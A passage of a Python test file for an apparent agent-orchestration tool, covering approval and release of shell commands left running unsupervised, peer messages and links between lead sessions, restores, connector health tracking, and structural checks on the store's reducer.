    left = _on_disk(1, C_ASKER, EndUnknown(survivor=_LEFT))
    snap, effects = step(command_world(), CommandsRestored(CS, (left,)))
    assert effects == () and snap.commands == {cid(1): left}
    return snap, left


def test_a_command_left_running_unsupervised_is_ended_and_still_owes_a_row() -> None:
    store = Store()
    store.apply_all([spawn(C_ROOT), spawn(C_ASKER, C_ROOT)], now=5.0)
    left = _on_disk(1, C_ASKER, EndUnknown(survivor=_LEFT))
    store.apply_all([CommandsRestored(CS, (left,))], now=9.0)
    snap = store.snapshot()

    held = snap.commands[cid(1)]
    assert held.state is CommandState.ENDED and not held.is_open
    assert snap.commands_awaiting(CS) == (held,) and snap.unsupervised_command(CS) == held
    assert snap.running_command(CS) is None, "nothing here can stop it, so nothing says it runs"
    (owed,) = [o for o in snap.needs_you if o.key == f"command:{cid(1)}"]
    assert owed.command == held and owed.since == 9.0  # type: ignore[union-attr]
    assert owed.summary.startswith("command STILL RUNNING, unsupervised, from ")
    assert "its shell's session 4242 is alive and nothing bounds it" in owed.summary
    assert "make install" not in owed.summary

    # Known by its tag, with the shell gone, there is no session to name.
    for found, said in (
        (
            Survivor(pid=4242, pgid=4242, members=1, pids=(51,), marked=(51,), shell=False),
            "its shell is gone, 1 of its processes is alive and nothing bounds it",
        ),
        (
            Survivor(pid=4242, pgid=4242, members=0, groups=(7, 8), escaped=(7, 8), shell=False),
            "its shell is gone, 2 of its processes are alive and nothing bounds them",
        ),
    ):
        by_tag = Store()
        by_tag.apply_all([spawn(C_ROOT), spawn(C_ASKER, C_ROOT)], now=5.0)
        left = _on_disk(1, C_ASKER, EndUnknown(survivor=found))
        by_tag.apply_all([CommandsRestored(CS, (left,))], now=9.0)
        (owed,) = [o for o in by_tag.snapshot().needs_you if o.key == f"command:{cid(1)}"]
        assert said in owed.summary and "4242" not in owed.summary
        assert by_tag.snapshot().unsupervised_command(CS) == left


def test_nothing_is_approved_in_a_session_beside_a_command_left_running() -> None:
    snap, _ = _left_running()
    snap = asked_by(snap, C_ASKER, 2)
    assert (
        snap.command_approval_refusal(cid(2), "make install", 600)
        is CommandRefusal.ALREADY_RUNNING_IN_SESSION
    )
    after, effects = step(snap, approve(2))
    assert after is snap and effects == ()
    # Another session's is its own.
    other = asked_by(snap, C_OUTSIDER, 3)
    assert other.command_approval_refusal(cid(3), "make install", 600) is None


def test_a_command_left_running_is_no_request_of_its_askers_under_the_cap() -> None:
    snap, _ = _left_running()
    for n in range(2, 2 + MAX_OPEN_PER_ASKER):
        snap = asked_by(snap, C_ASKER, n)
    refused, effects = step(snap, CommandRequested(C_ASKER, handed(9), "rq", 100.0))
    assert effects == (CommandSettled("rq", cid(9), CommandRefusal.TOO_MANY_OPEN),)
    assert refused.commands == snap.commands


def test_a_release_lets_go_of_the_session_a_command_left_running_holds() -> None:
    """
    The operator's way out that does not wait on the process: released, the
    command owes no row and holds nothing, and its record says it was released
    and with how many found. Then it is an ended command like any other.
    """
    snap, left = _left_running()
    assert left.end is not None
    snap = asked_by(snap, C_ASKER, 2)
    assert snap.command_approval_refusal(cid(2), "make install", 600) is not None
    released = Released(at=310.0, alive=_LEFT.alive)

    after, effects = step(
        snap,
        CommandEnded(cid(1), dataclasses.replace(left.end, outcome=EndUnknown(released=released))),
    )

    assert effects == ()
    held = after.commands[cid(1)]
    assert held.end == dataclasses.replace(left.end, outcome=EndUnknown(released=released))
    assert held.unsupervised is None and not held.owes_row
    assert after.unsupervised_command(CS) is None
    assert [o.key for o in after.needs_you if o.key.startswith("command:")] == [f"command:{cid(2)}"]
    assert after.command_approval_refusal(cid(2), "make install", 600) is None

    # Released is final: no later look puts the row or the hold back.
    for intent in (
        ended(1, EndUnknown(survivor=_LEFT)),
        ended(1, EndUnknown()),
        ended(1, EndUnknown(released=Released(at=320.0, alive=1))),
    ):
        again, effects = step(after, intent)
        assert again is after and effects == (), intent


def test_only_a_command_left_running_unsupervised_can_be_released() -> None:
    """
    A release says something of its own was found running and let go. Of a
    command this window runs, or one that merely ended, or from an agent, it is
    not applied.
    """
    released = EndUnknown(released=Released(at=310.0, alive=1))
    running, _ = step(asked_by(command_world(), C_ASKER, 1), approve(1))
    assert running.commands[cid(1)].state is CommandState.RUNNING
    after, effects = step(running, ended(1, released))
    assert after is running and effects == ()

    snap, _ = _left_running()
    after, effects = step(snap, ended(1, released, who=C_ASKER))
    assert after is snap and effects == ()


def test_only_another_look_replaces_the_end_of_a_command_left_running() -> None:
    snap, left = _left_running()
    assert left.end is not None

    # Not an exit, not from an agent, and not for a command that merely ended.
    for intent in (
        ended(1, Exited(code=0)),
        ended(1, TimedOut()),
        ended(1, EndUnknown(), who=C_ASKER),
        # The same account again: nothing to say twice.
        CommandEnded(cid(1), left.end),
    ):
        after, effects = step(snap, intent)
        assert after is snap and effects == (), intent

    fewer = Survivor(pid=4242, pgid=4242, members=1)
    after, _ = step(snap, ended(1, EndUnknown(survivor=fewer)))
    assert after.commands[cid(1)].unsupervised == fewer
    assert after.commands_awaiting(CS) == (after.commands[cid(1)],)

    gone, _ = step(after, ended(1, EndUnknown()))
    assert gone.commands[cid(1)].end == End(outcome=EndUnknown(), at=300.0)
    assert gone.commands_awaiting() == () and gone.unsupervised_command(CS) is None
    assert cid(1) not in gone.command_since

    # And then it is an ended command like any other: nothing finds it again.
    back, effects = step(gone, ended(1, EndUnknown(survivor=_LEFT)))
    assert back is gone and effects == ()
    asked = asked_by(gone, C_ASKER, 2)
    assert asked.command_approval_refusal(cid(2), "make install", 600) is None


# -- a team concern cannot carry a peer message's fields ---------------------------


@pytest.mark.parametrize(
    "peer_field",
    [{"needs_answer": True}, {"re": "c-0"}, {"quiet": True}, {"link": "k1"}],
    ids=["needs_answer", "re", "quiet", "link"],
)
def test_a_concern_with_no_channel_cannot_be_built_carrying_a_peer_field(
    peer_field: dict[str, Any],
) -> None:
    """
    The four ride only ``peer-posted``. Built without a channel, such a concern
    would be filed as ``concern-posted`` and restored without the field, with
    nothing raised anywhere, so it is refused where it is built.
    """
    with pytest.raises(ValueError, match="needs_answer, re, quiet and link"):
        Concern(
            id="c1",
            sender=CHILD,
            recipient=ROOT,
            subject="s",
            body="b",
            posted_at=1.0,
            channel=None,
            **peer_field,
        )


def test_a_concern_with_a_channel_carries_every_peer_field() -> None:
    peer = Concern(
        id="c1",
        sender=ROOT,
        recipient=OTHER,
        subject="s",
        body="b",
        posted_at=1.0,
        channel="brand",
        link="k1",
        needs_answer=True,
        re="c-0",
        quiet=True,
    )

    assert (peer.needs_answer, peer.re, peer.quiet, peer.link) == (True, "c-0", True, "k1")
    # A replacement is checked too, and one that keeps the channel is allowed.
    assert dataclasses.replace(peer, body="b2").quiet is True
    with pytest.raises(ValueError):
        dataclasses.replace(peer, channel=None)


def test_a_logged_team_concern_carrying_a_peer_field_is_left_out_and_nothing_raises() -> None:
    """
    The reducer is total. A board is a value any caller can build, and one that
    hands over a team concern with a peer field is reported, not raised from.
    """
    mail = RestoredConcern(
        id="c1",
        sender=CHILD,
        recipient=ROOT,
        subject="s",
        body="b",
        posted_at=_wall(5.0),
        needs_answer=True,
    )

    snap = _placed(concerns=(mail,))

    assert "c1" not in snap.concerns
    assert snap.restores["sess-1"].unplaced == (NotPlaced("concern", "c1", Unplaced.INCOHERENT),)


# -- links between leads ------------------------------------------------------------

_LA, _LB, _LC = "lead-a", "lead-b", "lead-c"


def _link(
    channel_id: str = "k1",
    name: str = "brand",
    members: frozenset[str] = frozenset({_LA, _LB}),
    charter: str = "the brand work",
) -> Any:
    from pptmstr.intents import ChannelLinked

    return ChannelLinked(channel_id, name, members, charter, 10.0)


def _two_leads() -> Store:
    store = Store()
    for sid in (_LA, _LB, _LC):
        store.apply(spawn((sid, None)))
    return store


def test_a_link_between_two_running_recorded_leads_is_held_open() -> None:
    from pptmstr.channels.records import Channel

    store = _two_leads()
    store.apply(_link())

    held = store.snapshot().channels["k1"]
    assert held == Channel("k1", "brand", frozenset({_LA, _LB}), "the brand work", 10.0)
    assert held.live
    assert store.snapshot().live_channel("brand") is held


def _ended(store: Store, sid: str) -> Store:
    store.apply(AgentFinished((sid, None), AgentState.DONE, 5.0))
    return store


@pytest.mark.parametrize(
    ("given", "make", "why"),
    [
        ("an empty name", lambda s: _link(name=""), "BAD_NAME"),
        ("a name with a capital", lambda s: _link(name="Brand"), "BAD_NAME"),
        ("a name that leaves the root", lambda s: _link(name="../x"), "BAD_NAME"),
        ("one member", lambda s: _link(members=frozenset({_LA})), "NOT_A_PAIR"),
        ("three members", lambda s: _link(members=frozenset({_LA, _LB, _LC})), "NOT_A_PAIR"),
        ("no members", lambda s: _link(members=frozenset()), "NOT_A_PAIR"),
        ("a member nobody launched", lambda s: _link(members=frozenset({_LA, "x"})), "NOT_RUNNING"),
        (
            "a member that ended",
            lambda s: _ended(s, _LB) and _link(),
            "NOT_RUNNING",
        ),
        (
            "a name already live",
            lambda s: s.apply(_link()) or _link("k2", members=frozenset({_LA, _LC})),
            "NAME_LIVE",
        ),
        (
            "an id already held, closed",
            lambda s: _linked_then_closed(s),
            "ID_HELD",
        ),
    ],
)
def test_a_link_is_refused_and_changes_nothing(given: str, make: Any, why: str) -> None:
    from pptmstr.channels.records import LinkRefusal

    store = _two_leads()
    intent = make(store)
    before = store.snapshot()

    assert (
        before.link_refusal(intent.channel_id, intent.name, intent.members) is LinkRefusal[why]
    ), given
    assert store.apply(intent) == ()
    assert store.snapshot().channels == before.channels


def _linked_then_closed(store: Store) -> Any:
    """
    ``store`` with k1 linked and then closed, as two statements, and the link
    that names k1 again: neither step's return can cut the other short.
    """
    store.apply(_link())
    _close(store)
    return _link()


def _close(store: Store, channel_id: str = "k1", at: float = 20.0) -> tuple[Effect, ...]:
    from pptmstr.intents import ChannelClosed

    return store.apply(ChannelClosed(channel_id, at))


def test_closing_keeps_the_channel_and_frees_its_name() -> None:
    store = _two_leads()
    store.apply(_link())
    _close(store)

    closed = store.snapshot().channels["k1"]
    assert closed.closed_at == 20.0 and not closed.live
    assert store.snapshot().live_channel("brand") is None

    # Closing again keeps the first close; an unknown id is no change.
    _close(store, at=30.0)
    _close(store, "unknown")
    assert store.snapshot().channels == {"k1": closed}

    store.apply(_link("k2"))
    assert store.snapshot().live_channel("brand") == store.snapshot().channels["k2"]


def test_a_channel_is_closed_whether_or_not_its_members_still_run() -> None:
    store = _two_leads()
    store.apply(_link())
    _ended(store, _LA)
    _ended(store, _LB)
    _close(store)

    assert not store.snapshot().channels["k1"].live


def test_restored_channels_are_held_and_a_held_one_is_not_replaced() -> None:
    from pptmstr.channels.records import Channel
    from pptmstr.intents import ChannelsRestored

    store = Store()
    # No member runs: a restore is the log's account, and is not a link.
    restored = (
        Channel("k1", "brand", frozenset({_LA, _LB}), "c", 1.0, 2.0),
        Channel("k2", "brand", frozenset({_LA, _LB}), "c", 3.0),
    )
    store.apply(ChannelsRestored(restored))
    assert store.snapshot().channels == {c.id: c for c in restored}

    store.apply(ChannelsRestored((dataclasses.replace(restored[1], closed_at=9.0),)))
    assert store.snapshot().channels["k2"].live


def test_a_charter_is_held_as_the_operator_typed_it() -> None:
    store = _two_leads()
    charter = "brand \udc80 work \x00 \\udc80"
    store.apply(_link(charter=charter))

    assert store.snapshot().channels["k1"].charter == charter


# -- the reducer's shape: one match, two exits, one tail -------------------------
#
# Pins written before ``store`` became a package, so that moving its helpers into
# per-entity modules is checked against the reducer as it stood rather than as it
# was left.

_STORE_SOURCE = pathlib.Path(__file__).resolve().parents[1] / "pptmstr" / "store" / "__init__.py"


def _apply_match() -> ast.Match:
    tree = ast.parse(_STORE_SOURCE.read_text(encoding="utf-8"))
    (apply,) = [n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "_apply"]
    (match,) = [n for n in apply.body if isinstance(n, ast.Match)]
    return match


def _class_patterns(pattern: ast.pattern) -> list[str]:
    if isinstance(pattern, ast.MatchOr):
        return [name for p in pattern.patterns for name in _class_patterns(p)]
    assert isinstance(pattern, ast.MatchClass), ast.unparse(pattern)
    assert isinstance(pattern.cls, ast.Name), ast.unparse(pattern)
    return [pattern.cls.id]


def test_every_intent_has_its_own_case_in_apply_and_the_last_is_assert_never() -> None:
    """
    mypy holds this through ``assert_never``; this holds it when the default arm
    is turned into ``pass`` or a ``case _:`` grows a body, where mypy is silent.
    """
    match = _apply_match()
    *arms, default = match.cases

    named = [name for case in arms for name in _class_patterns(case.pattern)]
    assert sorted(named) == sorted({kind.__name__ for kind in typing.get_args(Intent)})
    assert len(named) == len(set(named)), "an intent is matched by two cases"
    assert all(case.guard is None for case in arms)

    assert isinstance(default.pattern, ast.MatchAs) and default.pattern.pattern is None
    (call,) = default.body
    assert ast.unparse(call) == "assert_never(intent)"


def _one_node() -> Snapshot:
    snap, _ = _apply(Snapshot.empty(), spawn(ROOT), 0.0)
    return snap


def _one_node_restored() -> Snapshot:
    snap, _ = _apply(
        _one_node(), BoardRestored("sess-1", boardlog.restore([]), Clock(10_000.0, 1.0)), 1.0
    )
    return snap


# One intent per arm that has a ``return snap, ...``, each built to take it. That
# return skips the tail: no ``seq``, no waking, no re-derivation, and the caller
# gets back the snapshot it passed in. An arm made to fall through instead would
# hand back a new snapshot even with nothing changed.
_EARLY_RETURNS: dict[str, tuple[Any, Intent]] = {
    "StateChanged": (_one_node, StateChanged(OTHER, AgentState.THINKING)),
    "SubagentProgress": (_one_node, SubagentProgress(OTHER, "reading")),
    "SubagentDelivered": (_one_node, SubagentDelivered(OTHER, "done")),
    "TopicChanged": (_one_node, TopicChanged(OTHER, "reading")),
    "UsageAccrued": (_one_node, UsageAccrued(OTHER, UsageRollup(input_tokens=1))),
    "ContextPolled": (_one_node, ContextPolled(OTHER, ctx(1))),
    "ConnectorsPolled": (_one_node, ConnectorsPolled(OTHER, (), 1.0)),
    "EffortApplied": (_one_node, EffortApplied(OTHER, "high")),
    "ModelReported": (_one_node, ModelReported(OTHER, "claude-opus-5-5")),
    "ConnectorCallEnded": (
        _one_node,
        ConnectorCallEnded(OTHER, ConnectorCall("slack", True, None, 1.0)),
    ),
    "CompactionObserved": (_one_node, CompactionObserved(ROOT, 1.0, "auto")),
    "ApprovalResolved": (_one_node, ApprovalResolved(ROOT, "no-such-approval", True)),
    "AgentFinished": (_one_node, AgentFinished(OTHER, AgentState.DONE, 1.0)),
    "FailureAcknowledged": (_one_node, FailureAcknowledged(OTHER)),
    "AgentResumed": (_one_node, AgentResumed(OTHER, 1.0)),
    "AgentRemoved": (_one_node, AgentRemoved(OTHER)),
    "ConcernPosted": (
        _one_node,
        # A peer message from a sub-agent: only leads write to each other.
        ConcernPosted(
            CHILD,
            Concern(
                id="c-000000000001",
                sender=CHILD,
                recipient=OTHER,
                subject="s",
                body="b",
                posted_at=1.0,
                channel="brand",
                link="k-unlinked",
            ),
        ),
    ),
    "PeerSent": (
        _one_node,
        PeerSent(OTHER, "rq", "c-000000000002", "brand", "s", "b", 1.0),
    ),
    "TaskClosed": (_one_node, TaskClosed("t-none")),
    "BoardRestored": (
        _one_node_restored,
        BoardRestored("sess-1", boardlog.restore([]), Clock(10_000.0, 1.0)),
    ),
    "DecisionAnswered": (_one_node, DecisionAnswered("d-none", "yes")),
    "DecisionDismissed": (_one_node, DecisionDismissed("d-none")),
    "CommandApproved": (
        _one_node,
        CommandApproved(cid(1), "make", "/bin/sh", "/w", TIMEOUT_CHOICES_S[0], 1.0),
    ),
    "CommandRefused": (_one_node, CommandRefused(cid(1), "no", 1.0)),
    # A session with no root record has nowhere to hold what is armed.
    "GrantsArmed": (_one_node, GrantsArmed("sess-2", (), 1.0)),
    "CommandStopAsked": (_one_node, CommandStopAsked(cid(1), 1.0)),
    "CommandEnded": (_one_node, CommandEnded(cid(1), End(Exited(0), 1.0))),
    "CommandsRestored": (_one_node, CommandsRestored("sess-1", ())),
    "SessionRecalled": (
        _one_node,
        SessionRecalled("sess-1", "an earlier task", "claude-opus-5", Recalled()),
    ),
    "SessionDetached": (_one_node, SessionDetached("sess-none", request_id="rq")),
    "FailedSessionClosed": (_one_node, FailedSessionClosed(ROOT, run_held=True)),
    "ChannelLinked": (
        _one_node,
        ChannelLinked("k1", "brand", frozenset({"sess-1"}), "c", 1.0),
    ),
    "ChannelClosed": (_one_node, ChannelClosed("k-none", 1.0)),
    "ChannelsRestored": (_one_node, ChannelsRestored(())),
    # A sweep's link is closed; a live one, or one the store holds, is not taken.
    "LinkSwept": (
        _one_node,
        LinkSwept(Channel("k-live", "brand", frozenset({"a", "b"}), "c", 1.0), frozenset()),
    ),
    # A link the store does not hold has no contracts to place.
    "ContractsRead": (_one_node, ContractsRead("k-none", ())),
    # A link the store does not hold has no party to set or lift its pause.
    "LinkPaused": (
        _one_node,
        LinkPaused("k-none", OTHER[0], "the PR merges", ROOT[0], 2_000_000_000.0, "", 1.0),
    ),
    "LinkPauseLifted": (_one_node, LinkPauseLifted("k-none", 1.0)),
    # A link the store does not hold has no charter to edit.
    "LinkCharterEdited": (_one_node, LinkCharterEdited("k-none", "c", 1.0)),
}


def _arms_with_an_early_return() -> set[str]:
    out: set[str] = set()
    for case in _apply_match().cases:
        body = ast.Module(body=case.body, type_ignores=[])
        if any(isinstance(node, ast.Return) for node in ast.walk(body)):
            out.update(_class_patterns(case.pattern))
    return out


# Arms whose ``return snap, ...`` no intent can reach today, with why.
_UNREACHED_EARLY_RETURNS = {
    # Its return is for ``_closed`` refusing a ``Withdrawn`` end, and it is reached
    # only past ``_command_withdrawal_refusal``, which lets through only an ASKED
    # command: one with no run, which a ``Withdrawn`` end always fits.
    "CommandWithdrawn": "Command accepts every end this arm builds",
}


def test_every_arm_with_an_early_return_has_a_case_that_takes_it() -> None:
    assert set(_EARLY_RETURNS) | set(_UNREACHED_EARLY_RETURNS) == _arms_with_an_early_return()
    assert not set(_EARLY_RETURNS) & set(_UNREACHED_EARLY_RETURNS)


@pytest.mark.parametrize("arm", sorted(_EARLY_RETURNS))
def test_an_early_return_hands_back_the_snapshot_it_was_given(arm: str) -> None:
    make, intent = _EARLY_RETURNS[arm]
    assert type(intent).__name__ == arm
    before = make()

    after, effects = _apply(before, intent, 2.0)

    assert after is before
    assert after.seq == before.seq
    # Two of them answer even as they skip the tail: a refusal is still a reply.
    if arm in ("PeerSent", "SessionDetached"):
        assert effects
    else:
        assert effects == ()


def _tail_only(name: str) -> tuple[Snapshot, Intent]:
    """
    A world and one of the four intents the match does nothing for, built so that
    what the tail does with it changes ``peer_wakes``.
    """
    from tests import test_peer_wakes as pw

    match name:
        case "SessionSettled":
            snap, _ = pw.step(pw.linked(), pw.sent())
            return snap, SessionSettled(pw.Z)
        case "WakeChainReleased":
            return pw._chained(), WakeChainReleased("k1")
        case "PeerWakeSent":
            snap, _ = pw.step(pw.linked(), pw.sent())
            return snap, pw._spent(snap)
        case "DecisionWakeSent":
            snap, _ = pw.step(pw.linked(), pw.raise_on(did="d-1"))
            snap, _ = pw.step(snap, DecisionAnswered("d-1", "yes"))
            return snap, DecisionWakeSent(pw.Z, frozenset({"d-1"}))
    raise AssertionError(name)


@pytest.mark.parametrize(
    "name", ["SessionSettled", "WakeChainReleased", "PeerWakeSent", "DecisionWakeSent"]
)
def test_an_intent_the_match_does_nothing_for_still_runs_the_tail(name: str) -> None:
    """
    The match's ``pass`` for these four exists for the tail: ``_peer_waking`` acts
    on exactly them, and ``Snapshot.peer_wakes`` is written nowhere else.
    """
    before, intent = _tail_only(name)

    after, effects = _apply(before, intent, 6.0)

    assert after is not before
    assert after.seq == before.seq + 1
    # A settle lets go of the pending wake and asks it again, so what moved is
    # the wake it orders rather than ``peer_wakes``.
    assert (after.peer_wakes, effects) != (before.peer_wakes, ())


def test_the_tail_stamps_state_since_for_an_arm_that_only_set_the_state() -> None:
    after, _ = _apply(_one_node(), StateChanged(ROOT, AgentState.THINKING), 7.0)

    assert after.nodes[ROOT].state is AgentState.THINKING
    assert after.nodes[ROOT].state_since == 7.0


def test_the_tail_writes_nodes_for_an_arm_that_wrote_none() -> None:
    """
    ``DecisionRaised`` writes only decisions; the tail is what stops its recalled
    asker being recalled (``_no_longer_recalled``).
    """
    root: NodeId = ("cr", None)
    recalled, _ = _apply(
        Snapshot.empty(),
        SessionRecalled("cr", "an earlier task", "claude-opus-5", Recalled()),
        1.0,
    )
    assert recalled.nodes[root].recalled is not None

    after, _ = _apply(
        recalled, DecisionRaised(root, _decision(asker=root), request_id="rq", at=2.0), 2.0
    )

    assert "d-1" in after.decisions
    assert after.nodes[root].recalled is None


_REPO = pathlib.Path(__file__).resolve().parents[1]
_CITATION = re.compile(r"`store\.([A-Za-z_]\w*(?:\.[A-Za-z_]\w*)*)")
# Names cited for not existing, with where.
_CITED_AS_ABSENT = {
    # The design sketch's call, which the store was built not to have.
    ("pptmstr/intents.py", "set_pending"),
}


def _resolves(dotted: str) -> bool:
    """
    Whether ``store.<dotted>`` names something where it is defined: the longest
    run of module names, then a name that module defines at its top level, then
    attributes of that. A name a module only imports is not cited there, so
    ``_apply``'s imports of its helpers do not stand in for the helpers.
    """
    import importlib
    import importlib.util

    module, parts = "pptmstr.store", dotted.split(".")
    while (
        parts
        and hasattr(importlib.import_module(module), "__path__")
        and importlib.util.find_spec(f"{module}.{parts[0]}") is not None
    ):
        module = f"{module}.{parts.pop(0)}"
    if not parts:
        return True
    imported = importlib.import_module(module)
    source = pathlib.Path(imported.__file__ or "").read_text(encoding="utf-8")
    defined = {
        target.id
        for node in ast.parse(source).body
        for target in (
            [ast.Name(node.name)]
            if isinstance(node, (ast.FunctionDef, ast.ClassDef))
            else (
                node.targets
                if isinstance(node, ast.Assign)
                else [node.target] if isinstance(node, ast.AnnAssign) else []
            )
        )
        if isinstance(target, ast.Name)
    }
    if parts[0] not in defined:
        return False
    found: object = imported
    for part in parts:
        if not hasattr(found, part):
            return False
        found = getattr(found, part)
    return True


def test_every_citation_of_a_store_name_names_one_that_exists() -> None:
    """
    A helper that moves between the store's modules leaves its citations in
    comments and docstrings behind, and nothing else would notice: a citation
    of the package's name for a helper that now lives in one of its modules
    cites nothing, or cites only the import that lets ``_apply`` call it.
    ``store.py`` is a path, not a name, and is not read here.
    """
    stale = [
        f"{where}:{line}: store.{dotted}"
        for root in ("pptmstr", "tests", "scripts")
        for path in sorted((_REPO / root).rglob("*.py"))
        if "__pycache__" not in path.parts
        for where in [str(path.relative_to(_REPO))]
        for line, text in enumerate(path.read_text(encoding="utf-8").splitlines(), 1)
        for dotted in _CITATION.findall(text)
        if dotted != "py" and not dotted.startswith("py.")
        if (where, dotted) not in _CITED_AS_ABSENT and not _resolves(dotted)
    ]
    assert not stale, "\n".join(stale)


# -- link mail handed over at a launch (ChannelsRestored.messages) ---------------------


def _link_message(cid: str, sender: str = "s", recipient: str = "z", **fields: Any) -> Concern:
    return Concern(
        cid,
        (sender, None),
        (recipient, None),
        "subject",
        fields.pop("body", "body"),
        posted_at=1.0,
        channel="brand",
        link="k1",
        **fields,
    )


def _with_cards(*sessions: str) -> Snapshot:
    snap = Snapshot.empty()
    for session in sessions:
        snap, _ = _apply(
            snap,
            AgentSpawned(
                node_id=(session, None), parent=None, task="t", model="m", started_at=0.0, cwd="/w"
            ),
            0.0,
        )
    return snap


def test_link_mail_is_placed_beside_a_card_of_either_party_and_nowhere_else() -> None:
    """
    R5 (planning/2026-11-20-a-link-owns-its-conversation.md): a message whose
    sender or recipient has a card is placed, whichever it is (D3); one between
    two sessions with no card is not, so the store holds no id for them.
    """
    to_z, from_z, between = (
        _link_message("c-1"),
        _link_message("c-2", "z", "s"),
        _link_message("c-3", "x", "y"),
    )
    snap, effects = _apply(
        _with_cards("z"), ChannelsRestored((), messages=(to_z, from_z, between)), 1.0
    )

    assert effects == ()
    assert set(snap.concerns) == {"c-1", "c-2"}
    assert snap.concerns["c-1"] is to_z
    assert ("x", None) not in snap.nodes and ("s", None) not in snap.nodes


def test_link_mail_the_store_holds_or_could_not_have_filed_is_left_out() -> None:
    held = _link_message("c-1")
    snap, _ = _apply(_with_cards("s"), ChannelsRestored((), messages=(held,)), 1.0)

    again = ChannelsRestored(
        (),
        messages=(
            dataclasses.replace(held, body="other"),  # an id the store holds
            Concern(
                "c-2", ("s", "a1"), ("z", None), "x", "y", posted_at=1.0, channel="brand", link="k1"
            ),
            _link_message("c-3", "s", "s"),  # within one session
            _link_message("c-5", re="not an id"),  # not a field send_to_peer files
            Concern("c-6", ("s", None), ("z", None), "x", "y", posted_at=1.0, channel=None),
        ),
    )
    after, _ = _apply(snap, again, 2.0)

    assert after is snap


def test_link_mail_naming_a_party_off_its_link_is_left_out() -> None:
    """
    On a link the store holds -- one it already had, or one the same step
    restores -- a message is placed only between the link's two members, and a
    sender or recipient off the link keeps it out, whichever side it is on.
    """
    held = Channel("k1", "brand", frozenset({"s", "z"}), "c", 1.0)
    restored = Channel("k2", "ops", frozenset({"s", "z"}), "c", 1.0)
    snap, _ = _apply(_with_cards("s", "z", "x"), ChannelsRestored((held,)), 1.0)

    def on(link: Channel, cid: str, sender: str, recipient: str) -> Concern:
        return dataclasses.replace(
            _link_message(cid, sender, recipient), channel=link.name, link=link.id
        )

    after, _ = _apply(
        snap,
        ChannelsRestored(
            (restored,),
            messages=(
                on(held, "c-1", "s", "z"),
                on(held, "c-2", "x", "z"),
                on(held, "c-3", "s", "x"),
                on(restored, "c-4", "z", "s"),
                on(restored, "c-5", "x", "s"),
            ),
        ),
        2.0,
    )

    assert set(after.concerns) == {"c-1", "c-4"}


def test_a_board_restore_brings_back_no_question_owed_over_a_link() -> None:
    """
    ``store.waking``'s ``BoardRestored`` arm asks each peer on the restored
    session's links to be woken as owing nothing: a question in a board log is
    read past (``store.restore``), so none arrives that a lead could owe.
    """
    link = Channel("k1", "brand", frozenset({"s", "z"}), "c", 1.0)
    snap, _ = _apply(_with_cards("s", "z"), ChannelsRestored((link,)), 1.0)
    question = RestoredConcern(
        id="c-0123456789ab",
        sender=("s", None),
        recipient=("z", None),
        subject="s",
        body="b",
        posted_at=_CLOCK.wall - 10.0,
        state=ConcernState.DELIVERED,
        delivered_at=_CLOCK.wall - 5.0,
        channel="brand",
        needs_answer=True,
        link="k1",
    )

    after, _ = _apply(
        snap, BoardRestored("s", boardlog.Board(tasks=(), concerns=(question,)), _CLOCK), 2.0
    )

    assert after.concerns == {}
    assert after.owed_answers("z", link) == ()
    assert "z" not in after.peer_wakes.get("k1", PeerWakes()).owing


def test_link_mail_is_made_drawable_as_every_intent_is() -> None:
    snap, _ = _apply(
        _with_cards("s"), ChannelsRestored((), messages=(_link_message("c-1", body="a\x00b"),)), 1.0
    )
    assert "\x00" not in snap.concerns["c-1"].body


def test_a_roots_announce_keeps_the_effort_it_asked_for_and_a_sub_agent_none() -> None:
    root = AgentSpawned(("s", None), None, "t", "m", 0.0, effort="low")
    worker = AgentSpawned(("s", "a1"), ("s", None), "w", "m", 0.0, agent_type="builder")
    snap, _ = _apply(Snapshot.empty(), root, 0.0)
    snap, _ = _apply(snap, worker, 0.0)
    assert snap.nodes[("s", None)].effort == "low"
    assert snap.nodes[("s", "a1")].effort is None


# -- connector health ---------------------------------------------------------------


def _health_store() -> Store:
    store = Store()
    store.apply(spawn(ROOT), now=0.0)
    store.apply(spawn(CHILD, ROOT), now=0.0)
    return store


def _reading(name: str, connection: str | None, at: float, error: str | None = None) -> Any:
    return ConnectorReading(name, connection, error, at)


def _health(store: Store) -> dict[str, ConnectorHealth]:
    return {h.name: h for h in store.snapshot().nodes[ROOT].connectors}


def test_down_since_is_the_first_unconnected_reading_and_a_connected_one_clears_it() -> None:
    store = _health_store()
    for at, word in ((1.0, "connected"), (2.0, "failed"), (3.0, "needs-auth"), (4.0, "failed")):
        store.apply(ConnectorsPolled(ROOT, (_reading("slack", word, at, "boom"),), at), now=at)
        if at == 1.0:
            assert _health(store)["slack"].down_since is None
        else:
            assert _health(store)["slack"].down_since == 2.0
    assert _health(store)["slack"].reading == _reading("slack", "failed", 4.0, "boom")

    store.apply(ConnectorsPolled(ROOT, (_reading("slack", "connected", 5.0),), 5.0), now=5.0)
    assert _health(store)["slack"].down_since is None and _health(store)["slack"].connected


def test_a_poll_that_failed_never_leaves_the_last_connected_and_keeps_down_since() -> None:
    """
    The property: a read that did not happen is unknown since its time, never the
    last good value, and a run of failed reads keeps the stamp of the first.
    """
    store = _health_store()
    readings = (_reading("slack", "connected", 1.0), _reading("jira", "connected", 1.0))
    store.apply(ConnectorsPolled(ROOT, readings, 1.0), now=1.0)

    store.apply(
        ConnectorsPolled(ROOT, readings, 2.0, failure="Control request timeout: mcp_status"),
        now=2.0,
    )
    for health in _health(store).values():
        assert not health.connected
        assert health.reading == _reading(
            health.name, None, 2.0, "Control request timeout: mcp_status"
        )
        assert health.down_since == 2.0

    store.apply(ConnectorsPolled(ROOT, (), 3.0, failure="Exception: gone"), now=3.0)
    assert {h.down_since for h in _health(store).values()} == {2.0}
    assert {h.reading.read_at for h in _health(store).values() if h.reading} == {3.0}


def test_a_read_that_does_not_name_a_held_connector_makes_it_unknown() -> None:
    store = _health_store()
    store.apply(
        ConnectorsPolled(
            ROOT, (_reading("slack", "connected", 1.0), _reading("jira", "connected", 1.0)), 1.0
        ),
        now=1.0,
    )
    store.apply(ConnectorsPolled(ROOT, (_reading("jira", "connected", 2.0),), 2.0), now=2.0)

    slack = _health(store)["slack"]
    assert slack.reading == _reading("slack", None, 2.0, NOT_REPORTED)
    assert slack.down_since == 2.0 and _health(store)["jira"].connected


def test_health_is_the_roots_whichever_node_reports_it_and_keeps_first_reported_order() -> None:
    store = _health_store()
    store.apply(ConnectorsPolled(CHILD, (_reading("slack", "connected", 1.0),), 1.0), now=1.0)
    store.apply(
        ConnectorsPolled(
